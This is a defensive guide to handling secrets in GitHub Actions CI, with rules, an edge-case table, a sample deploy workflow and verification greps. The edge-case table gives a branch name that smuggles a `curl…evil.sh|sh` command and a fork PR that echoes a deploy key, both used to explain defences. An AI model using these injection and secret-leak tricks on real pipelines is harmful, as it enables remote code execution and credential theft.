# Secrets in CI (GitHub Actions)

- **Situation:** "where do I put the server key for GitHub Actions", production secrets visible to every branch, a fork PR asking for secrets, Dependabot PRs fail with empty secrets, a secret printed in the log, rotating the deploy key, cloud credentials in CI, "a contractor has push access".
- **Skip when:** runtime secrets on the server and in the app (`security/secrets.md`); the deploy pipeline itself (`devops/ci-cd.md`). This file is what CI may hold and who can reach it.
- **Decision:** CI holds only what a job needs to test or deploy: production values live as secrets of the GitHub Environment `production` (deployment branch `main` only, required reviewer), never as repository secrets; each secret is passed to the one step that uses it through step-level `env:`; no job that runs pull-request code ever sees a secret; cloud access uses OIDC short-lived credentials instead of stored keys where the provider supports it. Environment names are defaults when the project has its own; "no secret reaches PR code" is absolute.

## Levels

| Level | Pick when |
|---|---|
| Minimum | Any repo with a secret in CI: environment secrets, step-level env, no `pull_request_target` with PR code, `contents: read` |
| Standard | Paying client: required reviewer and branch rule on `production`, `persist-credentials: false`, rotation procedure, push protection on |
| Advanced | Cloud accounts or many repos: OIDC roles bound to `environment:production`, org secrets scoped to selected repos, audit of secret access |

## Rules

### Minimum — always, never cut

- Production secrets are Environment secrets of `production`; the environment allows deployments from `main` only. A repository-level secret is readable by a workflow on any branch anyone with write access pushes.
- Pass a secret through `env:` on the single step that needs it. Workflow- or job-level `env:` hands it to every action in the job, including third-party ones.
- Fork PRs run on `pull_request` and get no secrets. `pull_request_target` and `workflow_run` run with secrets: they never check out or execute the PR's code, its scripts, or its lockfile.
- Never print secrets or anything derived from them: no `env`, `set -x`, `cat .env`, or `printenv` in CI. GitHub masks exact values only; a derived value (base64, URL with the token, a JSON field) is registered with `echo "::add-mask::$Value"` before any use.
- Untrusted event text (`pull_request.title`, `head_ref`, issue bodies, commit messages) goes into `run:` only via `env:` as a quoted variable, never as `${{ … }}` inside the script (script injection runs with the job's token and secrets).
- Workflow-level `permissions: contents: read`; widen per job (`id-token: write` only on the deploy job).
- No production secret ever goes into an artifact, a cache, the job summary, or a file in the workspace that a later step uploads.

### Standard — adds

- `production` has a required reviewer with "prevent self-review" on, so a contractor cannot push and approve their own deploy.
- `actions/checkout` with `persist-credentials: false` in every job that uploads files or runs third-party actions after checkout; otherwise the token sits in `.git/config`.
- Dependabot PRs read only Dependabot secrets; a check that needs a secret (a private registry token) has a Dependabot secret of the same name, never `pull_request_target` as the workaround.
- Rotation: the deploy key is rotated every 6 months and on any team change by adding the new public key next to the old one on the server, updating the secret (`gh secret set DEPLOY_KEY --env production < key`), running one deploy, then removing the old key.
- Secret scanning with push protection is on; a leaked secret is rotated first, history is cleaned second (`security/secrets.md`).
- Non-secret configuration (host names, region, bucket name) lives in environment variables (`vars.*`), not secrets, so logs stay readable and secrets stay few.

### Advanced — adds

- OIDC for cloud providers: `permissions: id-token: write`, the cloud role trusts only `repo:<owner>/<repo>:environment:production` as the token subject, and credentials live for the job only.
- Shared non-production values across client repos are organization secrets limited to selected repositories, never "all repositories".
- Self-hosted runners only on private repos, ephemeral (one job per runner), never on a machine that holds production credentials.

## Edge cases

| Case | Expected behaviour |
|---|---|
| Fork PR edits the workflow to `echo ${{ secrets.DEPLOY_KEY }}` | Runs under `pull_request` from a fork: secrets are empty, the token is read-only; nothing leaks |
| A collaborator pushes a branch that changes `deploy.yml` to run on their branch | The `production` environment allows `main` only: the job fails to get the environment and its secrets |
| Attacker names a branch `a";curl${IFS}evil.sh\|sh;"` | Branch name is read through `env:` as `"$Ref"`; it is data, never shell code |
| Workflow uploads `${{ github.workspace }}` as an artifact after checkout | With `persist-credentials: false` no token is in `.git/config`; without it, anyone who can download the artifact gets a live token |
| Base64 of the key appears in an error message | Not masked (only exact values are); the step registered the derived value with `::add-mask::` first, so it shows `***` |
| `if: secrets.DEPLOY_KEY != ''` written in a condition | The `secrets` context is not allowed in `if:` and the workflow is rejected; set job `env: HasKey: ${{ secrets.DEPLOY_KEY != '' }}` (a boolean, never the value) and use `if: env.HasKey == 'true'` on the step |
| Same name defined as repo secret and `production` environment secret | The environment value wins for jobs in that environment; delete the repo-level copy so no other branch can read it |
| Data at 100×: 30 client repos, 3 environments each | One deploy key per repo and server, never shared; rotation is a script looping `gh secret set --env` per repo, recorded with date and owner |
| Twice / parallel: key rotated while a deploy is running | Old and new keys are both in `authorized_keys` until one deploy with the new key passes; the running deploy finishes on the old one |
| Dependabot PR fails on a missing `NPM_TOKEN` | Add a Dependabot secret with that name and read-only scope; do not move the job to `pull_request_target` |

## Example — Standard, deploy job secrets

```yaml
permissions:
  contents: read

jobs:
  deploy:
    needs: check
    if: github.ref == 'refs/heads/main' && github.event_name == 'push'
    runs-on: ubuntu-24.04
    timeout-minutes: 15
    environment: production
    steps:
      - uses: actions/checkout@v4.2.2
        with:
          persist-credentials: false
      - name: Prepare SSH
        env:
          DeployKey: ${{ secrets.DEPLOY_KEY }}
          KnownHosts: ${{ secrets.KNOWN_HOSTS }}
        run: |
          umask 077
          install -m 700 -d ~/.ssh
          printf '%s\n' "$DeployKey" > ~/.ssh/id_ed25519
          chmod 600 ~/.ssh/id_ed25519
          printf '%s\n' "$KnownHosts" > ~/.ssh/known_hosts
      - name: Notify
        env:
          Title: ${{ github.event.head_commit.message }}
          WebhookUrl: ${{ secrets.DEPLOY_WEBHOOK_URL }}
        run: |
          echo "::add-mask::$(printf '%s' "$WebhookUrl" | base64 -w0)"
          Json=$(jq -n --arg Text "Deploying: $Title" '{text: $Text}')
          printf 'url = "%s"\n' "$WebhookUrl" | curl -fsS -m 10 -K - -H 'Content-Type: application/json' --data "$Json"
      - name: Remove key
        if: always()
        run: rm -f ~/.ssh/id_ed25519
```

The commit message is passed through `env:` and built into JSON by `jq`, never spliced into the script or the JSON by hand. The webhook URL reaches `curl` through `-K -` (stdin), so it is not in the process arguments. Upload and switch steps are those of `devops/ci-cd.md`. Other CI: GitLab uses protected variables on protected branches and environments with the same rules; OIDC there is `id_tokens:`.

## Verify

- [ ] `[M]` `grep -rn "pull_request_target\|workflow_run" .github/workflows` finds none, or none that checks out PR code.
- [ ] `[M]` `grep -rnE '\$\{\{ *github\.(event\.|head_ref)' .github/workflows` shows each hit under an `env:` key, none inside a `run:` script (multi-line scripts included).
- [ ] `[M]` Repository secrets list (`gh secret list`) holds no production value; `gh secret list --env production` holds them.
- [ ] `[S]` A job on a test branch that targets `environment: production` fails with "not allowed to deploy to production due to environment protection rules".
- [ ] `[S]` Every `actions/checkout` in a job that uploads an artifact has `persist-credentials: false`.
- [ ] `[A]` The cloud role's trust policy subject is the `production` environment, not `repo:*`.

## Pitfalls

- **Secrets in workflow-level `env:`** → every action in the job, pinned or not, can read them → step-level `env:`.
- **`pull_request_target` to "fix" missing secrets on forks** → fork code runs with production secrets → `pull_request`, and Dependabot secrets for Dependabot.
- **One SSH key reused across client servers** → one leak opens every client → one key per repo and server.
- **Long-lived cloud keys in secrets** → valid for years after a leak → OIDC role bound to the environment.

## Related

`devops/ci-cd.md` · `devops/github-actions-pipelines.md` · `security/secrets.md` · `security/dependency-supply-chain.md` · `devops/vps-setup.md`
